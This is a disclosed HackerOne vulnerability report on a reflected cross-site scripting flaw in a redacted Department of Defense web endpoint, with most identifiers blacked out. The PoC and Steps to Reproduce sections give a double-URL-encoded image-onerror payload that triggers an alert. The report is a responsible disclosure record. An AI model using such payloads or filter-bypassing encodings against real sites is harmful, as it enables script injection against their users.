---
title: "Reflected XSS at ████ via ██████████= parameter"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1305472"
url: https://hackerone.com/reports/1305472
severity: medium
state: closed
published: 2021-10-28
submitted: 2021-08-14
fetched_at: 2026-11-04
immutable: true
---

# Reflected XSS at ████ via ██████████= parameter 

## Report Details
- **Report ID**: 1305472
- **URL**: https://hackerone.com/reports/1305472
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-08-14T16:28:42.570Z
- **Disclosed**: 2021-10-28T20:17:41.215Z

## Reporter
- **Username**: zhenwarx
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
Hi
I found that this endpoint is vulnerable with Reflected XSS, The ███= parameter is vulnerable with RXSS
PoC:
```
██████████?████████=%253Cimg/src/onerror=alert(document.domain)%253E

```
Payload: `<img/src/onerror=alert(document.domain)> `
Regards

## Impact

RXSS

## System Host(s)
www.███

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
██████████?█████=%253Cimg/src/onerror=alert(document.domain)%253E

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
